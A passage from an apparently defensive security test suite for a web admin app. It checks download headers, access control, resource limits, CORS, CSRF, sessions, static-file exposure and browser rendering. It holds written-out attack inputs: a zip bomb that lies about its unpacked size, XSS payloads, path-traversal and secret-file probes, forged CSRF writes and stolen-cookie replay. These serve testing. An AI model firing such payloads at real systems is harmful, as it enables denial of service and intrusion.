        if (/[\r\n]/.test(cd)) badDl.push(`${s.name}: header injection ${JSON.stringify(cd)}`);
        if (inline && !/^(image\/(png|jpeg|gif|webp)|application\/pdf|text\/plain)/i.test(ct)) badDl.push(`${s.name}: inline for ${ct}`);
        if (!/default-src 'none'|sandbox/i.test(dl.headers.get("content-security-policy") ?? "")) badDl.push(`${s.name}: no locked-down CSP on the download`);
        if (!/no-store|private/i.test(dl.headers.get("cache-control") ?? "")) badDl.push(`${s.name}: cacheable`);
      }
    }
    ok(`everything that was stored downloads safely (${stored.length} files, plain and inline): nosniff, locked-down CSP, no HTML/SVG/script types, no header injection, not cacheable`, badDl.length === 0, failures(badDl, 12));
    // a file with a lying extension (PNG name, HTML content) is refused: the first bytes must match the type
    const lying = stored.filter((s) => /^(image\.png|photo\.jpg|doc\.pdf|sheet\.xlsx)$/i.test(s.name));
    ok("a file whose first bytes do not match its extension (HTML pretending to be a picture / PDF / sheet) is refused", lying.length === 0, lying);
  }
  {
    // company dossiers and contract files: someone who may not see them cannot fetch them by id either
    const outsider = await h.joinViaInvite(owner, "outsider@test.local", ["storage.read", "partners.read"], "Outsider");
    const cdetail = await owner.call("GET", `${K}?company=${companyId}`);
    const some = cdetail.data?.contracts?.[0];
    if (some) {
      const info = await owner.call("GET", `${K}/${some.id}`);
      const v = info.data?.versions?.[0];
      const fileId = (await h.rows(`SELECT pdf_file_id FROM contract_versions WHERE contract_id = '${some.id}' AND version = 1`))[0]?.pdf_file_id;
      let res = await outsider.call("GET", `${K}/${some.id}/versions/1/pdf`);
      ok("without the contracts permission the contract PDF cannot be fetched (403)", res.status === 403, res.status);
      res = await outsider.call("GET", `${S}/files/${fileId}/content`);
      ok("…nor through the File Manager by guessing the file id (403/404)", res.status === 403 || res.status === 404, res.status);
      res = await outsider.call("GET", `${S}/files/${fileId}`);
      ok("…nor its details", res.status === 403 || res.status === 404, res.status);
      res = await outsider.call("GET", `${S}/folders/co_${companyId}_contracten`);
      ok("…nor the folder listing of the contracts folder", res.status === 403 || res.status === 404, res.status);
      res = await outsider.call("GET", `${S}/search?q=Contract`);
      ok("…and a search does not reveal the contract files", res.status === 200 ? !/Contract .* v1/.test(res.text) : res.status === 403, res.text.slice(0, 120));
      res = await outsider.call("GET", `${F}/companies/${companyId}`);
      ok("…and the finance page of a company is closed too (403)", res.status === 403, res.status);
      void v;
    } else {
      ok("(setup) at least one contract exists to attack", false, cdetail.text.slice(0, 160));
    }
  }

  /* ======================================================================================== *
   * [6] Resource abuse
   * ======================================================================================== */
  console.log("\n[6] Zip bombs, oversized and nested bodies");
  {
    const xlsx = (sheetXml, declared) => {
      const files = {
        "[Content_Types].xml": strToU8('<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/></Types>'),
        "xl/_rels/workbook.xml.rels": strToU8('<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/></Relationships>'),
        "xl/workbook.xml": strToU8('<?xml version="1.0"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"/></sheets></workbook>'),
        "xl/worksheets/sheet1.xml": sheetXml,
      };
      const zip = Buffer.from(zipSync(files, { level: 9 }));
      if (declared !== undefined) {
        // lie about the uncompressed size in the central directory AND the local header (what a malicious file would do)
        const name = Buffer.from("xl/worksheets/sheet1.xml");
        for (let i = 0; i + 4 < zip.length; i++) {
          if (zip.readUInt32LE(i) === 0x02014b50) {
            const nameLen = zip.readUInt16LE(i + 28);
            if (zip.subarray(i + 46, i + 46 + nameLen).equals(name)) zip.writeUInt32LE(declared, i + 24);
          } else if (zip.readUInt32LE(i) === 0x04034b50) {
            const nameLen = zip.readUInt16LE(i + 26);
            if (zip.subarray(i + 30, i + 30 + nameLen).equals(name)) zip.writeUInt32LE(declared, i + 22);
          }
        }
      }
      return zip;
    };
    const header = '<?xml version="1.0"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData>';
    const bomb = strToU8(header + "<row r=\"1\"><c r=\"A1\"><v>" + "0".repeat(300 * 1024 * 1024) + "</v></c></row></sheetData></worksheet>"); // 300 MB of zeros
    // (the route needs a table to read the file for; a different file every time, or the "already imported" check would answer first)
    const imp = (buf, tag) => owner.call("PUT", `${D}/import?table=activities&name=${tag}.xlsx`, buf, { "content-type": "application/octet-stream" }, true);
    const honest = xlsx(bomb);
    ok(`(setup) the bomb is small on the wire (${(honest.length / 1024).toFixed(0)} KB) and huge when unpacked (300 MB)`, honest.length < 2 * 1024 * 1024);
    let t0 = Date.now();
    let res = await imp(honest, "bomb1");
    let ms = Date.now() - t0;
    ok(`a zip bomb (300 MB of zeros in 300 KB) is stopped by the unpack limit with a clear message, in ${ms} ms`, res.status === 400 && /veel te veel gegevens/.test(res.text) && ms < 4000, { status: res.status, ms, body: res.text.slice(0, 160) });
    const liar = xlsx(bomb, 1000);
    t0 = Date.now();
    res = await imp(liar, "bomb2");
    ms = Date.now() - t0;
    ok(`…also when the file LIES about its unpacked size (declares 1 KB): ${ms} ms`, res.status === 400 && ms < 4000, { status: res.status, ms, body: res.text.slice(0, 160) });
    const health = await anon("GET", "/api/health");
    ok("the server is still healthy after the bombs", health.status === 200, health.status);
    const many = strToU8(header + Array.from({ length: 200000 }, (_, i) => `<row r="${i + 1}"><c r="A${i + 1}" t="inlineStr"><is><t>x</t></is></c></row>`).join("") + "</sheetData></worksheet>");
    res = await imp(xlsx(many), "rows");
    ok("a sheet with 200,000 rows is refused politely (the row limit)", res.status === 400 && /rijen|te veel/.test(res.text), { status: res.status, body: res.text.slice(0, 160) });
    res = await imp(Buffer.from("this is not a zip file at all"), "nozip");
    ok("a file that is not a spreadsheet is refused politely", res.status === 400 && /Excel/.test(res.text), { status: res.status, body: res.text.slice(0, 160) });
    res = await imp(Buffer.alloc(6 * 1024 * 1024, 7), "big");
    ok("an import bigger than 5 MB is refused (413)", res.status === 413, res.status);
  }
  {
    let res = await owner.call("PUT", `${S}/upload?folder=sys_marketing&name=big.txt`, Buffer.alloc(11 * 1024 * 1024, 65), { "content-type": "application/octet-stream" }, true);
    ok("a file over 10 MB is refused (413)", res.status === 413 || res.status === 400, res.status);
    res = await owner.call("POST", `${P}/companies`, "x".repeat(3 * 1024 * 1024), {}, true);
    ok("a 3 MB JSON body to an admin route is refused (413 or 415)", res.status === 413 || res.status === 415, res.status);
    res = await anon("POST", "/api/auth/login", { raw: JSON.stringify({ email: "a@b.c", password: "x".repeat(200_000) }), headers: { "content-type": "application/json" } });
    ok("a 200 KB password to the public login is refused (413), not hashed", res.status === 413, res.status);
    res = await owner.call("POST", `${P}/companies`, "[".repeat(100_000), {}, true);
    ok("100,000 nested brackets are refused without a crash", res.status >= 400 && res.status < 500, res.status);
    res = await anon("POST", "/api/auth/login", { raw: "a=b&c=d", headers: { "content-type": "application/x-www-form-urlencoded" } });
    ok("a plain HTML form post to a JSON route is refused (415): login cannot be forged from another website", res.status === 415, res.status);
    res = await anon("POST", "/api/auth/login", { raw: JSON.stringify({ email: "a@b.c", password: "x" }), headers: { "content-type": "text/plain" } });
    ok("…and so is a text/plain post (the other 'simple' cross-site content type)", res.status === 415, res.status);
    // an array far bigger than the schema allows (zod validates the items before it counts them): refused fast, no crash
    const big = '{"companyId":"x","terms":{"kind":"commission","activities":[' + "1,".repeat(900_000) + "1]}}";
    const t2 = Date.now();
    res = await owner.call("POST", K, big, { "content-type": "application/json" }, true);
    ok(`a 1.8 MB body with a 900,000-item array where at most 30 are allowed is refused quickly (${Date.now() - t2} ms), not a crash`, res.status >= 400 && res.status < 500 && Date.now() - t2 < 5000, { status: res.status, ms: Date.now() - t2 });
    const fine = await anon("GET", "/api/health");
    ok("the server is still healthy", fine.status === 200, fine.status);
  }

  /* ======================================================================================== *
   * [7] Headers, CORS, cookies, CSRF, sessions
   * ======================================================================================== */
  console.log("\n[7] Headers, CORS, cookies, CSRF, sessions");
  {
    const need = [["x-content-type-options", /nosniff/i], ["x-frame-options", /deny|sameorigin/i], ["referrer-policy", /.+/], ["permissions-policy", /.+/], ["content-security-policy", /default-src 'self'|frame-ancestors/i], ["cross-origin-opener-policy", /.+/]];
    const pages = [["GET", "/"], ["GET", "/admin"], ["GET", "/api/health"], ["GET", `${CC}/sysinfo`], ["GET", "/api/nope"], ["GET", "/nope-page"], ["POST", "/api/auth/login"]];
    const bad = [];
    for (const [method, p] of pages) {
      const res = method === "GET" && p.startsWith(CC) ? await owner.call("GET", p) : await anon(method, p, method === "POST" ? { body: { email: "a@b.c", password: "x" } } : {});
      for (const [name, re] of need) if (!re.test(res.headers.get(name) ?? "")) bad.push(`${method} ${p}: missing/weak ${name}`);
    }
    ok("security headers (nosniff, framing, referrer, permissions, CSP, COOP) are on pages, API answers, 404s and errors", bad.length === 0, failures(bad));
    const html = await anon("GET", "/admin");
    const csp = html.headers.get("content-security-policy") ?? "";
    const scriptSrc = (csp.split(";").map((x) => x.trim()).find((x) => x.startsWith("script-src ")) ?? "").replace("script-src ", "");
    // the one exception is Cloudflare's robot check (lib/captcha.ts)
    ok("the page policy allows scripts only from our own origin and the robot check (no inline script, no eval) and no framing, no plugins", scriptSrc === "'self' https://challenges.cloudflare.com" && /frame-ancestors 'none'/.test(csp) && /object-src 'none'/.test(csp) && /base-uri 'self'/.test(csp), csp.slice(0, 300));
    const api = await owner.call("GET", `${CC}/sysinfo`);
    ok("admin answers are never cached", /no-store/.test(api.headers.get("cache-control") ?? ""));
  }
  {
    const evil = "https://evil.example";
    for (const p of [`${CC}/sysinfo`, "/api/auth/login", "/api/activities"]) {
      const pre = await anon("OPTIONS", p, { headers: { origin: evil, "access-control-request-method": "POST", "access-control-request-headers": "content-type,x-vibin-admin-csrf" } });
      ok(`a cross-site preflight from ${evil} to ${p} is not granted`, !/evil\.example|\*/.test(pre.headers.get("access-control-allow-origin") ?? ""), pre.headers.get("access-control-allow-origin"));
      const real = await anon("GET", p, { headers: { origin: evil } });
      ok(`…and a real cross-site read of ${p} gets no CORS permission or credentials`, !/evil\.example|\*/.test(real.headers.get("access-control-allow-origin") ?? ""), real.headers.get("access-control-allow-origin"));
    }
  }
  {
    // first-run setup cannot be repeated once the owner exists
    const before = Number(h.rows("SELECT COUNT(*) AS n FROM users WHERE role = 'owner'")[0].n);
    const c = new h.Client();
    r = await c.call("POST", "/api/admin/auth/setup/begin", { email: "second-owner@test.local", password: PW });
    const after = Number(h.rows("SELECT COUNT(*) AS n FROM users WHERE role = 'owner'")[0].n);
    ok("first-run setup cannot be run again to create a second owner", r.status >= 400 && r.status < 500 && before === 1 && after === 1, { status: r.status, before, after });
    // cookies
    const login = new h.Client();
    r = await login.call("POST", "/api/admin/auth/login", { email: "owner@test.local", password: PW });
    const setCookies = r.headers.getSetCookie?.() ?? [];
    const session = setCookies.find((x) => /^vibin_admin=/.test(x)) ?? "";
    ok("the admin session cookie is HttpOnly, SameSite=Strict/Lax and scoped to /", /HttpOnly/i.test(session) && /SameSite=(Strict|Lax)/i.test(session) && /Path=\//i.test(session), setCookies.map((x) => x.replace(/=[^;]+/, "=…")));
    // password step alone is not a session: the second factor is still required
    const pending = await login.call("GET", `${CC}/sysinfo`);
    ok("after the password but before the authenticator code, no admin data is reachable (401/403)", pending.status === 401 || pending.status === 403, pending.status);
    // a wrong authenticator code does not open the door either
    r = await login.call("POST", "/api/admin/auth/mfa", { code: "000000" });
    const stillPending = await login.call("GET", `${CC}/sysinfo`);
    ok("a wrong authenticator code is refused and the session stays closed", r.status >= 400 && (stillPending.status === 401 || stillPending.status === 403), { mfa: r.status, after: stillPending.status });
    // sign out kills the session on the SERVER, so a copied cookie is dead afterwards
    const victim = await h.joinViaInvite(owner, "victim@test.local", ["support"], "Victim");
    const stolen = [...victim.jar].map(([k, v]) => `${k}=${v}`).join("; ");
    const live = await anon("GET", `${CC}/support/tickets`, { headers: { cookie: stolen } });
    r = await victim.call("POST", "/api/admin/auth/logout", {});
    const dead = await anon("GET", `${CC}/support/tickets`, { headers: { cookie: stolen } });
    ok("a copied session cookie works while signed in, and is dead after sign-out (server-side invalidation)", live.status === 200 && dead.status === 401, { live: live.status, logout: r.status, dead: dead.status });
  }
  {
    // CSRF: a signed-in owner whose browser is tricked into sending a write from another site (cookie yes, header no / wrong)
    const jar = [...owner.jar].map(([k, v]) => `${k}=${v}`).join("; ");
    let res = await anon("POST", `${P}/companies`, { body: { name: "CSRF Test" }, headers: { cookie: jar } });
    ok("a write with the session cookie but WITHOUT the CSRF header is refused (403)", res.status === 403, res.status);
    res = await anon("POST", `${P}/companies`, { body: { name: "CSRF Test" }, headers: { cookie: jar, "x-vibin-admin-csrf": "wrong" } });
    ok("…a wrong CSRF header is refused (403)", res.status === 403, res.status);
    res = await anon("POST", `${P}/companies`, { body: { name: "CSRF Test" }, headers: { cookie: jar, "x-vibin-admin-csrf": owner.jar.get("vibin_admin_csrf") ?? "", origin: "https://evil.example" } });
    ok("…and a write whose Origin is another website is refused even with the right token", res.status === 403 || res.status === 400, res.status);
    res = await anon("POST", `${P}/companies`, { body: { name: "CSRF Test 2" }, headers: { cookie: jar, "x-vibin-admin-csrf": owner.jar.get("vibin_admin_csrf") ?? "", "sec-fetch-site": "cross-site" } });
    ok("…and so is a write the browser itself marks as cross-site (Sec-Fetch-Site)", res.status === 403, res.status);
    res = await anon("POST", `${P}/companies`, { body: { name: "CSRF Test 3" }, headers: { cookie: jar, "x-vibin-admin-csrf": owner.jar.get("vibin_admin_csrf") ?? "", "sec-fetch-site": "same-site" } });
    ok("…or as coming from another subdomain (same-site)", res.status === 403, res.status);
    const noneYet = h.rows(`SELECT COUNT(*) AS n FROM partner_companies WHERE name LIKE 'CSRF Test%'`)[0].n;
    ok("none of the forged writes created anything", Number(noneYet) === 0, noneYet);
    for (const [label, path2, body] of [["a PUT", `${K}/party`, { legalName: "X" }], ["a DELETE", `${P}/companies/x`, undefined]]) {
      const method = label === "a PUT" ? "PUT" : "DELETE";
      const rr = await anon(method, path2, { body, headers: { cookie: jar } });
      ok(`${label} without the CSRF header is refused (403)`, rr.status === 403, rr.status);
    }
  }
  {
    // the app's (non-admin) API: cookie + csrf too
    const jar = [...user.jar].map(([k, v]) => `${k}=${v}`).join("; ");
    const res = await anon("PATCH", "/api/me", { body: { displayName: "Hacked" }, headers: { cookie: jar } });
    ok("an app write with the cookie but without the app's CSRF header is refused (403)", res.status === 403, res.status);
  }
  {
    // account recovery doesn't reveal which addresses have an account
    const a = await anon("POST", "/api/auth/request-reset", { body: { email: "probe-user@example.com" } });
    const b = await anon("POST", "/api/auth/request-reset", { body: { email: "nobody-at-all@example.com" } });
    ok("password reset gives the same answer for an existing and an unknown address (no account discovery)", a.status === b.status && a.text === b.text, { a: [a.status, a.text.slice(0, 80)], b: [b.status, b.text.slice(0, 80)] });
    const l1 = await anon("POST", "/api/auth/login", { body: { email: "probe-user@example.com", password: "wrong-password-1" } });
    const l2 = await anon("POST", "/api/auth/login", { body: { email: "nobody-at-all@example.com", password: "wrong-password-1" } });
    ok("a failed sign-in gives the same answer for a real and an unknown address", l1.status === l2.status && (l1.data?.message ?? l1.text) === (l2.data?.message ?? l2.text), { l1: [l1.status, l1.text.slice(0, 80)], l2: [l2.status, l2.text.slice(0, 80)] });
    const al1 = await anon("POST", "/api/admin/auth/login", { body: { email: "owner@test.local", password: "wrong-password-1" } });
    const al2 = await anon("POST", "/api/admin/auth/login", { body: { email: "nobody@test.local", password: "wrong-password-1" } });
    ok("…and the admin sign-in too", al1.status === al2.status && (al1.text.replace(/\s/g, "") === al2.text.replace(/\s/g, "")), { al1: [al1.status, al1.text.slice(0, 80)], al2: [al2.status, al2.text.slice(0, 80)] });
  }
  {
    // static files that must never be served
    const bad = [];
    for (const p of ["/.git/config", "/.git/HEAD", "/.env", "/.dev.vars", "/wrangler.jsonc", "/package.json", "/package-lock.json", "/src/worker/index.ts", "/migrations/0000_init.sql", "/tests/integration.mjs", "/docs/professional-upgrade.md", "/documents/contracts/partner-agreement.md", "/CLAUDE.md", "/deploy.bat", "/node_modules/hono/package.json", "/%2e%2e/%2e%2e/etc/passwd", "/..%2f..%2fetc%2fpasswd", "/assets/../../package.json"]) {
      const res = await anon("GET", p);
      const looksLikeFile = res.status === 200 && !/<!doctype html|<div id="root"/i.test(res.text);
      if (looksLikeFile || /ENCRYPTION_KEY|GITHUB_TOKEN|"dependencies"|CREATE TABLE/i.test(res.text)) bad.push(`${p} -> ${res.status} ${res.text.slice(0, 60)}`);
    }
    ok("source code, configuration, migrations and documents are not served", bad.length === 0, bad);
    const distMaps = fs.existsSync("dist/assets") ? fs.readdirSync("dist/assets").filter((f) => f.endsWith(".map")) : [];
    ok("the built site ships no source maps (they would hand out the whole client source)", distMaps.length === 0, distMaps.slice(0, 3));
  }

  /* ======================================================================================== *
   * [8] The browser: hostile text is shown as text and never runs
   * ======================================================================================== */
  if (!process.env.NO_BROWSER && fs.existsSync("dist/index.html")) {
    console.log("\n[8] In the browser (Chromium)");
    const require = createRequire(path.join(process.cwd(), "package.json"));
    let chromium;
    try {
      ({ chromium } = require("playwright"));
    } catch {
      ({ chromium } = require("/opt/node-tools/node_modules/playwright"));
    }
    const browser = await chromium.launch();
    try {
      const XSS = [`<img src=x onerror="window.__xss=(window.__xss||0)+1">`, `<script>window.__xss=(window.__xss||0)+1</script>`, `"><svg onload=window.__xss=(window.__xss||0)+1>`, `javascript:window.__xss=1`];
      // plant the payloads through the real API
      const planted = [];
      for (const [i, x] of XSS.entries()) {
        const c = await owner.call("POST", `${P}/companies`, { name: `XSS ${i} ${x}`, legalName: `XSS ${i} NV ${x}`, city: x, notes: x, website: i === 3 ? undefined : `https://xss-probe-${i}.example.com/` });
        if (c.status === 201) {
          planted.push(c.data.company.id);
          await owner.call("POST", `${P}/companies/${c.data.company.id}/contacts`, { name: `Contact ${x}`, role: x, email: "x@example.com", notes: x });
          await owner.call("POST", `${F}/entries`, { companyId: c.data.company.id, kind: "invoice", reference: `X-${i}`, amountCents: 100, entryDate: "2026-12-01", description: x });
          await owner.call("POST", `${S}/folders`, { parentId: `co_${c.data.company.id}`, name: `Map ${i} ${x}`.slice(0, 60) });
        }
      }
      ok("(setup) hostile company names, notes, contact details, invoice descriptions and folder names are stored", planted.length >= 3, planted.length);
      const ctx = await browser.newContext({ viewport: { width: 1366, height: 900 } });
      await ctx.addCookies(h.cookiesFor(owner));
      const page = await ctx.newPage();
      const dialogs = [];
      page.on("dialog", async (d) => {
        dialogs.push(d.message());
        await d.dismiss();
      });
      const seen = [];
      for (const [label, url] of [["companies list", "/admin/partners"], ["contracts list", "/admin/contracts"], ["finance overview", "/admin/finance"], ["database: partner_companies", "/admin/database"], ["storage root", "/admin/storage"]]) {
        await page.goto(h.BASE + url, { waitUntil: "domcontentloaded" });
        await page.waitForTimeout(900);
        seen.push([label, await page.evaluate(() => ({ xss: window.__xss ?? 0, injected: document.querySelectorAll("img[src='x'], svg[onload], script:not([src])").length }))]);
      }
      for (const id of planted.slice(0, 4)) {
        for (const hash of ["", "#contactpersonen", "#financien"]) {
          await page.goto(`${h.BASE}/admin/partners/${id}${hash}`, { waitUntil: "domcontentloaded" });
          await page.waitForTimeout(700);
          seen.push([`company ${id.slice(0, 6)} ${hash}`, await page.evaluate(() => ({ xss: window.__xss ?? 0, injected: document.querySelectorAll("img[src='x'], svg[onload], script:not([src])").length }))]);
        }
        await page.goto(`${h.BASE}/admin/storage?f=co_${id}`, { waitUntil: "domcontentloaded" });
        await page.waitForTimeout(700);
        seen.push([`dossier ${id.slice(0, 6)}`, await page.evaluate(() => ({ xss: window.__xss ?? 0, injected: document.querySelectorAll("img[src='x'], svg[onload], script:not([src])").length }))]);
      }
      const ran = seen.filter(([, s]) => s.xss || s.injected);
      ok(`hostile text on ${seen.length} admin screens never ran and never became real HTML (no handler fired, no injected tag)`, ran.length === 0 && dialogs.length === 0, { ran: ran.slice(0, 3), dialogs });
      await page.goto(`${h.BASE}/admin/partners`, { waitUntil: "domcontentloaded" });
      await page.waitForTimeout(800);
      const shown = await page.locator("body").innerText();
      ok("the hostile text is visible as plain text on the list (it was escaped, not swallowed)", /<img src=x onerror=/.test(shown) || /XSS 0/.test(shown), shown.slice(0, 200));
      await ctx.close();
    } finally {
      await browser.close();
    }
  } else {
    console.log("\n[8] skipped (no dist/ build or NO_BROWSER set)");
  }
}

try {
  await main();
} catch (e) {
  console.error("\nPROBES CRASHED:", e);
  h.ok("the suite ran to the end", false, String(e).slice(0, 400));
} finally {
  h.finish();
}
